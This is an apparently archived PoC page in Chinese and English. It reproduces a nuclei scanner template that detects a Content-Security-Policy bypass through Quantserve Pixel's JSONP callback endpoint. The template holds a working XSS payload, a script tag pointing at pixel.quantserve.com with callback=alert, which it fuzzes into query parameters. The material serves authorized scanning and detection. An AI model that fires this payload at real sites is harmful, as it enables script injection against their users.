---
title: 'quantserve-pixel-csp-bypass: Content-Security-Policy Bypass - Quantserve Pixel'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Quantserve Pixel
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/quantserve-pixel-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/spRLFPX_bAYT8cLxypvmR8_yQl0Ug-YnH4aimqBKvVvWsLSygbnC6sfmlXUd15v1cpacrrL0a8ohkk7K1Lz0lA6H56OHpo1h8zynlkPJDwGz9GE_iQvTy9oq
references:
- https://s4e.io/tools/quantserve-pixel-content-security-policy-bypass-scanner
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-quantserve-segapi_28965
- https://github.com/renniepak/CSPBypass
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
---

# quantserve-pixel-csp-bypass: Content-Security-Policy Bypass - Quantserve Pixel

> 数据来源：[BiuPoC](https://poc.biu.life/ti/spRLFPX_bAYT8cLxypvmR8_yQl0Ug-YnH4aimqBKvVvWsLSygbnC6sfmlXUd15v1cpacrrL0a8ohkk7K1Lz0lA6H56OHpo1h8zynlkPJDwGz9GE_iQvTy9oq) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Quantserve Pixel
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: quantserve-pixel-csp-bypass

info:
  name: Content-Security-Policy Bypass - Quantserve Pixel
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,quantserve-pixel,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "quantserve.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: quantserve_pixel_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://pixel.quantserve.com/api/segments.json?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "quantserve_pixel_csp_xss == true"
# digest: 490a00463044022010d9cfd11c51f6f5db6e01211fd3b26877fedf186d19e8d7348932616f8a4a2c02202d3d50822c8261f68c50c8a36b031503244d27eb7934efd6b9d0f465286a0a58:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_quantserve-pixel-csp-bypass-content-security-policy-bypass-quantserve-pixel.yaml`](../../pocs/2025/2025_quantserve-pixel-csp-bypass-content-security-policy-bypass-quantserve-pixel.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/quantserve-pixel-csp-bypass.yaml
- https://s4e.io/tools/quantserve-pixel-content-security-policy-bypass-scanner
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-quantserve-segapi_28965
- https://github.com/renniepak/CSPBypass
- https://github.com/renniepak/CSPBypass/blob/main/data.tsv
